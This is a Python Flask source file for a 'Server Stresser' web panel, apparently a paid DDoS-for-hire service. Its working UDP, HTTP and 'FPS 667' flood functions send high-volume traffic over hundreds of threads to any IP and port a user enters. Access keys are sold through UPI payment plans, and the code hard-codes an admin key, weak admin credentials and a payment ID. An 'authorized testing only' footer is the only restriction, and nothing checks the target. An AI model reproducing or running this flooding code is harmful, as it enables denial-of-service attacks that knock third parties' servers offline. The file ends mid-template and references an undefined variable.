#!/usr/bin/env python3
"""
SERVER STRESSER - COMPLETE WORKING
Admin Key: 1999
UPI ID: 8542088909@ybl
"""

import subprocess
import sys
import os
import time
import socket
import threading
import random
import json
import gc
import secrets
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor
from functools import wraps
import requests
import psutil
from flask import Flask, render_template_string, request, jsonify, session, redirect, url_for

# ============ AUTO INSTALL PACKAGES ============
def install_packages():
    packages = {'flask': 'flask', 'requests': 'requests', 'psutil': 'psutil'}
    for module, package in packages.items():
        try:
            __import__(module)
            print(f"[✓] {package} already installed")
        except ImportError:
            print(f"[*] Installing {package}...")
            try:
                subprocess.check_call(
                    [sys.executable, '-m', 'pip', 'install', package, '--break-system-packages'],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL
                )
                print(f"[✓] {package} installed")
            except:
                print(f"[!] Could not install {package}")

install_packages()

# ============ IMPORTS ============
app = Flask(__name__)
app.secret_key = secrets.token_hex(32)

# ============ GLOBAL ============
stop_attack_flag = False
attack_stats = {'sent': 0, 'failed': 0, 'total': 0, 'start_time': None}
UPI_ID = "8542088909@ybl"
pending_payments = {}

# ============ PAYMENT PLANS ============
PLANS = {
    'basic': {'id': 'basic', 'name': 'Basic Plan', 'price': 199, 'validity': 10},
    'premium': {'id': 'premium', 'name': 'Premium Plan', 'price': 499, 'validity': 30},
    'pro': {'id': 'pro', 'name': 'Pro Plan', 'price': 999, 'validity': 90},
    'ultimate': {'id': 'ultimate', 'name': 'Ultimate Plan', 'price': 1999, 'validity': 365}
}

# ============ QR CODE GENERATOR ============
def generate_upi_qr(upi_id, amount, name):
    """Generate UPI QR Code - Simple version"""
    try:
        import qrcode
        import base64
        from io import BytesIO
        
        upi_string = f"upi://pay?pa={upi_id}&pn={name}&am={amount}&cu=INR"
        
        qr = qrcode.QRCode(version=1, box_size=10, border=5)
        qr.add_data(upi_string)
        qr.make(fit=True)
        
        img = qr.make_image(fill_color="black", back_color="white")
        
        buffered = BytesIO()
        img.save(buffered, format="PNG")
        img_str = base64.b64encode(buffered.getvalue()).decode()
        
        return img_str
    except:
        return None

# ============ AUTHORIZATION ============
class AuthSystem:
    def __init__(self):
        self.keys = {'1999': {'is_admin': True, 'days_left': 'UNLIMITED'}}
    
    def validate_key(self, key):
        if key in self.keys:
            return True, "✅ Valid"
        return False, "❌ Invalid"
    
    def is_admin_key(self, key):
        return key == "1999"
    
    def get_remaining_days(self, key):
        return 'UNLIMITED'

auth_system = AuthSystem()

# ============ DECORATOR ============
def require_auth(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if session.get('authenticated'):
            return f(*args, **kwargs)
        key = request.args.get('key') or request.form.get('key')
        if key:
            is_valid, msg = auth_system.validate_key(key)
            if is_valid:
                session['authenticated'] = True
                session['key'] = key
                session['is_admin'] = auth_system.is_admin_key(key)
                session['days_left'] = auth_system.get_remaining_days(key)
                return f(*args, **kwargs)
            return render_template_string(LOGIN_HTML, error=msg)
        return render_template_string(LOGIN_HTML)
    return decorated

# ============ LOGIN HTML ============
LOGIN_HTML = """
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Login</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',sans-serif;min-height:100vh;display:flex;justify-content:center;align-items:center;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);padding:20px}
.login-container{background:rgba(20,20,30,0.9);border-radius:30px;padding:50px;max-width:450px;width:100%;border:1px solid rgba(255,215,0,0.1);text-align:center}
.login-container h1{font-size:2.5em;background:linear-gradient(135deg,#ffd700,#ff8c00);-webkit-background-clip:text;-webkit-text-fill-color:transparent}
.login-container input{width:100%;padding:15px;border:1px solid rgba(255,215,0,0.2);border-radius:12px;background:rgba(255,255,255,0.05);color:white;font-size:16px;margin-bottom:15px}
.login-container input:focus{outline:none;border-color:#ffd700}
.login-btn{width:100%;padding:15px;background:linear-gradient(135deg,#ffd700,#ff8c00);border:none;border-radius:12px;font-size:18px;font-weight:700;cursor:pointer;color:#0a0a0f}
.buy-btn{margin-top:10px;padding:12px;background:linear-gradient(135deg,#00d2ff,#0077b6);border:none;border-radius:12px;font-size:16px;font-weight:700;cursor:pointer;color:#fff;width:100%}
.error-msg{color:#ff4444;margin-top:15px}
</style>
</head>
<body>
<div class="login-container">
<h1>🔐 SERVER STRESSER</h1>
<p style="color:rgba(255,255,255,0.3);margin:20px 0">Enter Key to Continue</p>
<form method="POST" action="/login">
<input type="password" name="key" placeholder="🔑 Enter Your Key" required>
<button type="submit" class="login-btn">🔓 Unlock</button>
</form>
<a href="/buy-key"><button class="buy-btn">🛒 Buy Key</button></a>
{% if error %}<div class="error-msg">{{ error }}</div>{% endif %}
</div>
</body>
</html>
"""

# ============ ATTACK FUNCTIONS ============

def udp_flood(ip, port, threads=500, count=999999):
    global stop_attack_flag, attack_stats
    stop_attack_flag = False
    attack_stats = {'sent': 0, 'failed': 0, 'total': 0, 'start_time': time.time()}
    
    packets = [random._urandom(random.choice([1024, 2048, 4096, 8192, 16384, 32768, 65500])) for _ in range(50)]
    
    def send_packet():
        global stop_attack_flag, attack_stats
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            i = 0
            while not stop_attack_flag and attack_stats['total'] < count:
                try:
                    for _ in range(10):
                        if stop_attack_flag:
                            break
                        sock.sendto(packets[i % len(packets)], (ip, port))
                        attack_stats['sent'] += 1
                        attack_stats['total'] += 1
                        i += 1
                except:
                    attack_stats['failed'] += 1
        except:
            attack_stats['failed'] += 1
    
    executor = ThreadPoolExecutor(max_workers=threads)
    futures = [executor.submit(send_packet) for _ in range(threads)]
    
    try:
        while not stop_attack_flag and attack_stats['total'] < count:
            time.sleep(0.1)
            if int(time.time()) % 2 == 0:
                elapsed = time.time() - attack_stats['start_time']
                pps = attack_stats['sent'] / elapsed if elapsed > 0 else 0
                print(f"📊 Sent: {attack_stats['sent']:,} | PPS: {int(pps):,}")
    finally:
        executor.shutdown(wait=False)
    
    return attack_stats

def http_flood(ip, port, threads=300, count=999999):
    global stop_attack_flag, attack_stats
    stop_attack_flag = False
    attack_stats = {'sent': 0, 'failed': 0, 'total': 0, 'start_time': time.time()}
    
    ua = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36']
    
    def send_req():
        global stop_attack_flag, attack_stats
        s = requests.Session()
        while not stop_attack_flag and attack_stats['total'] < count:
            try:
                for _ in range(10):
                    if stop_attack_flag:
                        break
                    s.get(f"http://{ip}:{port}/", headers={'User-Agent': random.choice(ua)}, timeout=0.5)
                    attack_stats['sent'] += 1
                    attack_stats['total'] += 1
            except:
                attack_stats['failed'] += 1
    
    executor = ThreadPoolExecutor(max_workers=threads)
    futures = [executor.submit(send_req) for _ in range(threads)]
    try:
        while not stop_attack_flag and attack_stats['total'] < count:
            time.sleep(0.05)
    finally:
        executor.shutdown(wait=False)
    return attack_stats

def fps_667_attack(ip, port, count=999999, threads=500):
    global stop_attack_flag, attack_stats
    stop_attack_flag = False
    attack_stats = {'sent': 0, 'failed': 0, 'total': 0, 'start_time': time.time()}
    
    packets = [random._urandom(random.choice([512, 1024, 2048, 4096, 8192])) for _ in range(100)]
    
    def send_fps():
        global stop_attack_flag, attack_stats
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            i = 0
            while not stop_attack_flag and attack_stats['total'] < count:
                try:
                    for _ in range(10):
                        if stop_attack_flag:
                            break
                        sock.sendto(packets[i % len(packets)], (ip, port))
                        attack_stats['sent'] += 1
                        attack_stats['total'] += 1
                        i += 1
                except:
                    attack_stats['failed'] += 1
        except:
            attack_stats['failed'] += 1
    
    executor = ThreadPoolExecutor(max_workers=threads)
    futures = [executor.submit(send_fps) for _ in range(threads)]
    try:
        while not stop_attack_flag and attack_stats['total'] < count:
            time.sleep(0.05)
            if int(time.time()) % 2 == 0:
                elapsed = time.time() - attack_stats['start_time']
                pps = attack_stats['sent'] / elapsed if elapsed > 0 else 0
                print(f"📊 FPS: Packets: {attack_stats['sent']:,} | PPS: {int(pps):,}")
    finally:
        executor.shutdown(wait=False)
    return attack_stats

# ============ FLASK ROUTES ============
@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        key = request.form.get('key')
        is_valid, msg = auth_system.validate_key(key)
        if is_valid:
            session['authenticated'] = True
            session['key'] = key
            session['is_admin'] = auth_system.is_admin_key(key)
            session['days_left'] = auth_system.get_remaining_days(key)
            return redirect(url_for('index'))
        return render_template_string(LOGIN_HTML, error=msg)
    if session.get('authenticated'):
        return redirect(url_for('index'))
    return render_template_string(LOGIN_HTML)

@app.route('/logout')
def logout():
    session.clear()
    return redirect(url_for('login'))

@app.route('/')
@require_auth
def index():
    return render_template_string(MAIN_HTML, days_left=session.get('days_left'), is_admin=session.get('is_admin'))

@app.route('/buy-key')
def buy_key():
    return render_template_string(BUY_HTML, plans=PLANS)

@app.route('/payment/<plan_id>')
def payment_page(plan_id):
    plan = PLANS.get(plan_id)
    if not plan:
        return "Invalid plan!"
    
    # Generate QR
    qr_img = generate_upi_qr(UPI_ID, plan['price'], UPI_NAME)
    
    return render_template_string(PAYMENT_HTML, plan=plan, qr=qr_img, upi_id=UPI_ID)

@app.route('/submit-payment', methods=['POST'])
def submit_payment():
    tx_id = request.form.get('transaction_id')
    name = request.form.get('name')
    email = request.form.get('email')
    plan_id = request.form.get('plan_id')
    
    if not tx_id or not name or not email or not plan_id:
        return "All fields required!", 400
    
    plan = PLANS.get(plan_id)
    if not plan:
        return "Invalid plan!", 400
    
    pending_payments[tx_id] = {
        'name': name,
        'email': email,
        'plan': plan,
        'amount': plan['price'],
        'timestamp': datetime.now().isoformat(),
        'verified': False,
        'plan_id': plan_id
    }
    
    print("\n" + "="*60)
    print("💰 NEW PAYMENT RECEIVED!")
    print("="*60)
    print(f"👤 User: {name}")
    print(f"📧 Email: {email}")
    print(f"📦 Plan: {plan['name']}")
    print(f"💰 Amount: ₹{plan['price']}")
    print(f"💳 TX ID: {tx_id}")
    print("="*60)
    
    return render_template_string(PAYMENT_SUBMITTED_HTML, name=name, tx_id=tx_id, plan=plan)

@app.route('/admin/login', methods=['GET', 'POST'])
def admin_login():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')
        if username == "admin" and password == "admin123":
            session['admin_logged_in'] = True
            return redirect(url_for('admin_dashboard'))
        return render_template_string(ADMIN_LOGIN_HTML, error="Invalid credentials!")
    return render_template_string(ADMIN_LOGIN_HTML)

@app.route('/admin/dashboard')
def admin_dashboard():
    if not session.get('admin_logged_in'):
        return redirect(url_for('admin_login'))
    
    pending_list = []
    for tx_id, data in pending_payments.items():
        if not data.get('verified', False):
            pending_list.append({
                'tx_id': tx_id,
                'name': data['name'],
                'email': data['email'],
                'plan': data['plan'],
                'amount': data['amount']
            })
    
    return render_template_string(ADMIN_DASHBOARD_HTML, pending=pending_list)

@app.route('/admin/verify/<tx_id>', methods=['POST'])
def admin_verify(tx_id):
    if not session.get('admin_logged_in'):
        return jsonify({'error': 'Unauthorized'}), 401
    if tx_id not in pending_payments:
        return jsonify({'error': 'Not found'}), 404
    
    pending_payments[tx_id]['verified'] = True
    key = secrets.token_hex(32)
    pending_payments[tx_id]['key'] = key
    
    print(f"\n✅ Payment Verified! Key: {key}\n")
    return jsonify({'success': True, 'key': key})

@app.route('/admin/delete/<tx_id>', methods=['POST'])
def admin_delete(tx_id):
    if not session.get('admin_logged_in'):
        return jsonify({'error': 'Unauthorized'}), 401
    if tx_id in pending_payments:
        del pending_payments[tx_id]
        return jsonify({'success': True})
    return jsonify({'error': 'Not found'}), 404

@app.route('/admin/logout')
def admin_logout():
    session.pop('admin_logged_in', None)
    return redirect(url_for('login'))

@app.route('/api/udp', methods=['POST'])
@require_auth
def udp_api():
    global stop_attack_flag
    stop_attack_flag = False
    data = request.json
    ip, port = data.get('ip'), data.get('port')
    count, threads = data.get('count', 999999), data.get('threads', 500)
    if not ip or not port:
        return jsonify({'error': 'IP and Port required'}), 400
    try:
        stats = udp_flood(ip, port, threads, count)
        return jsonify({'sent': stats['sent'], 'failed': stats['failed'], 'total': stats['total']})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/load', methods=['POST'])
@require_auth
def load_api():
    global stop_attack_flag
    stop_attack_flag = False
    data = request.json
    ip, port = data.get('ip'), data.get('port')
    test_type = data.get('test_type', 'http')
    count, threads = data.get('count', 999999), data.get('threads', 300)
    if not ip or not port:
        return jsonify({'error': 'IP and Port required'}), 400
    try:
        stats = http_flood(ip, port, threads, count)
        return jsonify({'success': stats['sent'], 'failed': stats['failed'], 'total': stats['total']})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/fps667', methods=['POST'])
@require_auth
def fps_api():
    global stop_attack_flag
    stop_attack_flag = False
    data = request.json
    ip, port = data.get('ip'), data.get('port')
    count, threads = data.get('count', 999999), data.get('threads', 500)
    if not ip or not port:
        return jsonify({'error': 'IP and Port required'}), 400
    try:
        stats = fps_667_attack(ip, port, count, threads)
        return jsonify({'sent': stats['sent'], 'failed': stats['failed'], 'total': stats['total']})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/stop', methods=['POST'])
@require_auth
def stop_api():
    global stop_attack_flag
    stop_attack_flag = True
    gc.collect()
    return jsonify({'status': 'stopped'})

# ============ HTML TEMPLATES ============

MAIN_HTML = """
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>🔥 Server Stresser</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',sans-serif;min-height:100vh;display:flex;justify-content:center;align-items:center;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);padding:20px}
.container{background:rgba(20,20,30,0.9);backdrop-filter:blur(20px);border-radius:30px;padding:40px;max-width:950px;width:100%;border:1px solid rgba(255,215,0,0.1)}
.header{text-align:center;padding-bottom:20px;border-bottom:1px solid rgba(255,215,0,0.1)}
.header h1{font-size:2.5em;background:linear-gradient(135deg,#ffd700,#ff8c00);-webkit-background-clip:text;-webkit-text-fill-color:transparent}
.input-area{display:grid;grid-template-columns:1fr 0.8fr 0.8fr 0.8fr;gap:10px;margin:20px 0}
.input-area input,.input-area select{padding:12px;border:1px solid rgba(255,255,255,0.06);border-radius:10px;background:rgba(255,255,255,0.03);color:rgba(255,255,255,0.8);font-size:13px;outline:none}
.buttons{display:grid;grid-template-columns:1fr 1fr 1fr 0.8fr;gap:8px;margin:15px 0}
.btn{padding:12px;border:none;border-radius:10px;font-size:13px;font-weight:700;cursor:pointer;transition:all 0.3s;text-transform:uppercase}
.btn:hover{transform:translateY(-2px)}
.btn-stress{background:linear-gradient(135deg,#ffd700,#f57c00);color:#0a0a0f}
.btn-udp{background:linear-gradient(135deg,#00d2ff,#0077b6);color:#fff}
.btn-fps{background:linear-gradient(135deg,#ff6b6b,#c0392b);color:#fff}
.btn-stop{background:linear-gradient(135deg,#ff4444,#cc0000);color:#fff}
.btn:disabled{opacity:0.4;cursor:not-allowed}
.stats{display:grid;grid-template-columns:repeat(5,1fr);gap:10px;margin:15px 0;padding:15px;background:rgba(0,0,0,0.3);border-radius:12px}
.stat{text-align:center}
.stat .value{font-size:1.4em;font-weight:700;color:#ffd700}
.stat .value.sent{color:#00ff41}
.stat .value.failed{color:#ff4444}
.stat .value.pps{color:#4fc3f7}
.stat .label{font-size:0.6em;color:rgba(255,255,255,0.15);text-transform:uppercase}
.logs{background:rgba(0,0,0,0.3);border-radius:12px;padding:15px;max-height:150px;overflow-y:auto;font-family:monospace;font-size:12px;margin-top:15px}
.log-line{padding:3px 0;color:rgba(255,255,255,0.3)}
.log-line .time{color:rgba(255,255,255,0.1);margin-right:10px}
.log-line.success{color:#00ff41}
.log-line.error{color:#ff4444}
.log-line.info{color:#4fc3f7}
.log-line.attack{color:#ffd700}
.footer{text-align:center;margin-top:20px;color:rgba(255,255,255,0.08)}
.logout-btn{background:rgba(255,255,255,0.05);border:1px solid rgba(255,255,255,0.06);color:rgba(255,255,255,0.4);padding:6px 14px;border-radius:8px;cursor:pointer;float:right;font-size:0.75em}
@media(max-width:600px){.input-area{grid-template-columns:1fr}.buttons{grid-template-columns:1fr 1fr}.stats{grid-template-columns:repeat(3,1fr)}}
</style>
</head>
<body>
<div class="container">
<div class="header">
<h1>🔥 SERVER STRESSER</h1>
<p style="color:rgba(255,255,255,0.3)">⚡ Load Testing Platform</p>
<div style="display:flex;justify-content:space-between;margin-top:10px">
<span style="color:#00ff41;font-size:0.8em">🔑 Admin: {{ days_left }}</span>
<form method="GET" action="/logout"><button type="submit" class="logout-btn">🚪 Logout</button></form>
</div>
</div>
<div class="input-area">
<input type="text" id="attackIp" placeholder="🎯 Target IP">
<input type="number" id="attackPort" placeholder="🔌 Port">
<select id="attackType"><option value="http">🌐 HTTP</option><option value="tcp">🔗 TCP</option><option value="udp">📦 UDP</option></select>
<input type="number" id="attackThreads" placeholder="🧵 Threads" value="500">
</div>
<div class="buttons">
<button class="btn btn-stress" id="stressBtn">🔥 HTTP</button>
<button class="btn btn-udp" id="udpBtn">💧 UDP</button>
<button class="btn btn-fps" id="fpsBtn">🎯 FPS</button>
<button class="btn btn-stop" id="stopBtn">⏹ STOP</button>
</div>
<div class="stats">
<div class="stat"><div class="value sent" id="statSent">0</div><div class="label">Sent</div></div>
<div class="stat"><div class="value failed" id="statFailed">0</div><div class="label">Failed</div></div>
<div class="stat"><div class="value" id="statTotal">0</div><div class="label">Total</div></div>
<div class="stat"><div class="value pps" id="statPps">0</div><div class="label">PPS</div></div>
<div class="stat"><div class="value" id="statTime">0s</div><div class="label">Time</div></div>
</div>
<div class="logs" id="attackLogs">
<div class="log-line info"><span class="time">[System]</span> 🔥 Server Stresser Ready</div>
</div>
<div class="footer">🔥 Server Stresser · For Authorized Testing Only</div>
</div>
<script>
let running=false,interval=null,startTime=null,sent=0,failed=0;
function addLog(msg,type='info'){const l=document.getElementById('attackLogs');const d=document.createElement('div');d.className='log-line '+type;const t=new Date().toLocaleTimeString();d.innerHTML='<span class="time">['+t+']</span> '+msg;l.appendChild(d);l.scrollTop=l.scrollHeight;}
function stopAll(){running=false;if(interval)clearInterval(interval);addLog('⏹ Attack Stopped','stop');document.getElementById('stopBtn').disabled=false;fetch('/api/stop',{method:'POST'});}
function resetBtns(){['stressBtn','udpBtn','fpsBtn','stopBtn'].forEach(i=>document.getElementById(i).disabled=false);}
async function startAttack(type){const ip=document.getElementById('attackIp').value.trim();const port=parseInt(document.getElementById('attackPort').value);const testType=document.getElementById('attackType').value;const threads=parseInt(document.getElementById('attackThreads').value)||500;if(!ip){addLog('❌ Enter IP','error');return;}if(!port||port<1||port>65535){addLog('❌ Invalid Port','error');return;}
running=true;sent=0;failed=0;startTime=Date.now();
['stressBtn','udpBtn','fpsBtn'].forEach(i=>document.getElementById(i).disabled=true);document.getElementById('stopBtn').disabled=false;
if(interval)clearInterval(interval);interval=setInterval(()=>{const e=Math.floor((Date.now()-startTime)/1000);const pps=Math.floor(sent/(e||1));document.getElementById('statSent').textContent=sent;document.getElementById('statFailed').textContent=failed;document.getElementById('statTotal').textContent=sent+failed;document.getElementById('statPps').textContent=pps;document.getElementById('statTime').textContent=e+'s';},500);
const names={'stress':'HTTP FLOOD','udp':'UDP FLOOD','fps':'FPS 667'};
addLog('🚀 Starting '+names[type]+' on '+ip+':'+port,'attack');
let endpoint='/api/load';let body={ip,port,test_type:testType,count:999999,threads};
if(type==='udp'){endpoint='/api/udp';body={ip,port,count:999999,threads};}
else if(type==='fps'){endpoint='/api/fps667';body={ip,port,count:999999,threads};}
try{const r=await fetch(endpoint,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body)});const result=await r.json();sent=result.success||result.sent||0;failed=result.failed||0;addLog('✅ Complete: '+sent+' sent, '+failed+' failed','success');}catch(e){addLog('❌ Error: '+e.message,'error');}
running=false;resetBtns();if(interval)clearInterval(interval);}
document.getElementById('stressBtn').onclick=()=>startAttack('stress');
document.getElementById('udpBtn').onclick=()=>startAttack('udp');
document.getElementById('fpsBtn').onclick=()=>startAttack('fps');
document.getElementById('stopBtn').onclick=stopAll;
</script>
</body>
</html>
"""

PAYMENT_HTML = """
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>UPI Payment</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',sans-serif;min-height:100vh;display:flex;justify-content:center;align-items:center;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);padding:20px}
.container{background:rgba(20,20,30,0.9);border-radius:30px;padding:40px;max-width:500px;width:100%;border:1px solid rgba(255,215,0,0.1);text-align:center}
h1{color:#ffd700;font-size:2em}
.price{color:#00ff41;font-size:2.5em;font-weight:700;margin:10px 0}
.upi-id{background:rgba(0,255,65,0.1);padding:15px;border-radius:10px;margin:15px 0;border:1px solid rgba(0,255,65,0.2)}
.upi-id .id{color:#00ff41;font-family:monospace;font-size:1.2em}
.qr-container{margin:20px 0;padding:20px;background:white;border-radius:15px;display:inline-block}
.qr-container img{max-width:200px}
.form-group{margin:10px 0;text-align:left}
.form-group label{color:rgba(255,255,255,0.3);font-size:0.8em;display:block}
.form-group input{width:100%;padding:12px;border:1px solid rgba(255,255,255,0.1);border-radius:10px;background:rgba(255,255,255,0.05);color:white}
.btn{width:100%;padding:15px;background:linear-gradient(135deg,#ffd700,#ff8c00);border:none;border-radius:12px;font-weight:700;cursor:pointer;font-size:16px;color:#0a0a0f;margin-top:10px}
.steps{text-align:left;padding:15px;background:rgba(0,0,0,0.2);border-radius:10px;margin:15px 0}
.steps ol{color:rgba(255,255,255,0.5);font-size:0.8em;padding-left:20px}
.steps ol li{margin:5px 0}
.steps ol li strong{color:#ffd700}
a{color:rgba(255,255,255,0.2);text-decoration:none}
</style>
</head>
<body>
<div class="container">
<h1>💳 UPI Payment</h1>
<div class="price">₹{{ plan.price }}</div>
<p style="color:rgba(255,255,255,0.3)">{{ plan.name }} - {{ plan.validity }} days</p>
<div class="upi-id"><div style="color:rgba(255,255,255,0.3);font-size:0.7em">📱 Pay to UPI ID</div><div class="id">{{ upi_id }}</div></div>
<div class="qr-container">
{% if qr %}
<img src="data:image/png;base64,{{ qr }}" alt="QR Code">
{% else %}
<p style="color:red">QR Code unavailable</p>
{% endif %}
</div>
<div class="steps"><ol><li><strong>Step 1:</strong> Scan QR or copy UPI ID</li><li><strong>Step 2:</strong> Pay ₹{{ plan.price }} via UPI</li><li><strong>Step 3:</strong> Copy transaction ID</li><li><strong>Step 4:</strong> Fill details below</li></ol></div>
<form method="POST" action="/submit-payment">
<input type="hidden" name="plan_id" value="{{ plan.id }}">
<div class="form-group"><label>👤 Your Name</label><input type="text" name="name" placeholder="Enter your name" required></div>
<div class="form-group"><label>📧 Your Email</label><input type="email" name="email" placeholder="Enter your email" required></div>
<div class="form-group"><label>💳 Transaction ID</label><input type="text" name="transaction_id" placeholder="e.g., 1234567890" required></div>
<button type="submit" class="btn">📤 Submit for Verification</button>
</form>
<a href="/buy-key">← Change Plan</a>
</div>
</body>
</html>
"""

PAYMENT_SUBMITTED_HTML = """
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Payment Submitted</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',sans-serif;min-height:100vh;display:flex;justify-content:center;align-items:center;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);padding:20px}
.container{background:rgba(20,20,30,0.9);border-radius:30px;padding:40px;max-width:500px;width:100%;text-align:center;border:1px solid rgba(255,215,0,0.1)}
h1{color:#ffd700;font-size:2em}
.msg{color:rgba(255,255,255,0.5);margin:20px 0}
.tx-id{background:rgba(0,0,0,0.3);padding:15px;border-radius:10px;color:#00ff41;font-family:monospace}
.btn{display:inline-block;padding:12px 30px;background:linear-gradient(135deg,#ffd700,#ff8c00);color:#0a0a0f;text-decoration:none;border-radius:12px;font-weight:700;margin-top:20px}
</style>
</head>
<body>
<div class="container">
<h1>✅ Payment Submitted!</h1>
<div class="msg">Your payment is pending admin verification</div>
<div class="tx-id">Transaction ID: {{ tx_id }}</div>
<p style="color:rgba(255,255,255,0.2);margin:15px 0;font-size:0.8em">Admin will verify and generate your key</p>
<a href="/login" class="btn">🔓 Check Key Status</a>
</div>
</body>
</html>
"""

BUY_HTML = """
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Buy Key</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',sans-serif;min-height:100vh;display:flex;justify-content:center;align-items:center;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);padding:20px}
.container{background:rgba(20,20,30,0.9);border-radius:30px;padding:40px;max-width:800px;width:100%;border:1px solid rgba(255,215,0,0.1)}
h1{text-align:center;color:#ffd700;font-size:2.2em}
.subtitle{text-align:center;color:rgba(255,255,255,0.3);margin-bottom:30px}
.plans{display:grid;grid-template-columns:1fr 1fr;gap:15px}
.plan-card{background:rgba(255,255,255,0.03);border:1px solid rgba(255,255,255,0.06);border-radius:16px;padding:20px;text-align:center}
.plan-card .name{color:rgba(255,255,255,0.8);font-size:1.2em;font-weight:700}
.plan-card .price{color:#ffd700;font-size:1.8em;font-weight:900;margin:10px 0}
.plan-card .validity{color:rgba(255,255,255,0.3);font-size:0.8em}
.pay-btn{display:inline-block;padding:10px 25px;background:linear-gradient(135deg,#ffd700,#ff8c00);border:none;border-radius:8px;font-weight:700;margin-top:10px;cursor:pointer;color:#0a0a0f;text-decoration:none}
.btn-back{display:block;text-align:center;padding:12px;background:rgba(255,255,255,0.05);border:1px solid rgba(255,255,255,0.06);border-radius:10px;color:rgba(255,255,255,0.4);margin-top:20px;text-decoration:none}
@media(max-width:600px){.plans{grid-template-columns:1fr}}
</style>
</head>
<body>
<div class="container">
<h1>🛒 Buy Key</h1>
<p class="subtitle">Choose a plan and pay via UPI</p>
<div class="plans">
{% for plan_id, plan in plans.items() %}
<div class="plan-card">
<div class="name">{{ plan.name }}</div>
<div class="price">₹{{ plan.price }}</div>
<div class="validity">⏰ {{ plan.validity }} Days</div>
<a href="/payment/{{ plan_id }}" class="pay-btn">💰 Pay Now</a>
</div>
{% endfor %}
</div>
<a href="/login" class="btn-back">← Back to Login</a>
</div>
</body>
</html>
"""

ADMIN_LOGIN_HTML = """
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Admin Login</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',sans-serif;min-height:100vh;display:flex;justify-content:center;align-items:center;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);padding:20px}
.container{background:rgba(20,20,30,0.9);border-radius:30px;padding:40px;max-width:400px;width:100%;text-align:center;border:1px solid rgba(255,215,0,0.1)}
h1{color:#ffd700;font-size:2em}
.subtitle{color:rgba(255,255,255,0.3);margin-bottom:30px}
.form-group{margin:15px 0;text-align:left}
.form-group label{color:rgba(255,255,255,0.3);font-size:0.8em;display:block}
.form-group input{width:100%;padding:12px;border:1px solid rgba(255,255,255,0.1);border-radius:10px;background:rgba(255,255,255,0.05);color:white}
.btn{width:100%;padding:15px;background:linear-gradient(135deg,#ffd700,#ff8c00);border:none;border-radius:12px;font-weight:700;cursor:pointer;font-size:16px;color:#0a0a0f}
.error{color:#ff4444;margin:10px 0}
a{color:rgba(255,255,255,0.2);text-decoration:none}
</style>
</head>
<body>
<div class="container">
<h1>👑 Admin Login</h1>
<p class="subtitle">Verify payments and generate keys</p>
<form method="POST">
<div class="form-group"><label>Username</label><input type="text" name="username" placeholder="Enter username" required></div>
<div class="form-group"><label>Password</label><input type="password" name="password" placeholder="Enter password" required></div>
{% if error %}<div class="error">{{ error }}</div>{% endif %}
<button type="submit" class="btn">🔐 Login</button>
</form>
<a href="/">← Back to Home</a>
</div>
</body>
</html>
"""

ADMIN_DASHBOARD_HTML = """
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Admin Dashboard</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',sans-serif;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);min-height:100vh;padding:20px}
.container{max-width:1200px;margin:0 auto}
.header{display:flex;justify-content:space-between;align-items:center;padding:20px;background:rgba(20,20,30,0.9);border-radius:15px;margin-bottom:20px;border:1px solid rgba(255,215,0,0.1)}
.header h1{color:#ffd700;font-size:1.8em}
.logout-btn{background:rgba(255,68,68,0.1);color:#ff4444;border:1px solid rgba(255,68,68,0.2);padding:8px 20px;border-radius:8px;text-decoration:none}
.section{background:rgba(20,20,30,0.9);border-radius:15px;padding:20px;margin-bottom:20px;border:1px solid rgba(255,215,0,0.1)}
.section h2{color:#ffd700;font-size:1.2em;margin-bottom:15px}
table{width:100%;border-collapse:collapse}
th{text-align:left;color:rgba(255,255,255,0.3);padding:10px;border-bottom:1px solid rgba(255,255,255,0.05)}
td{color:rgba(255,255,255,0.8);padding:10px;border-bottom:1px solid rgba(255,255,255,0.03)}
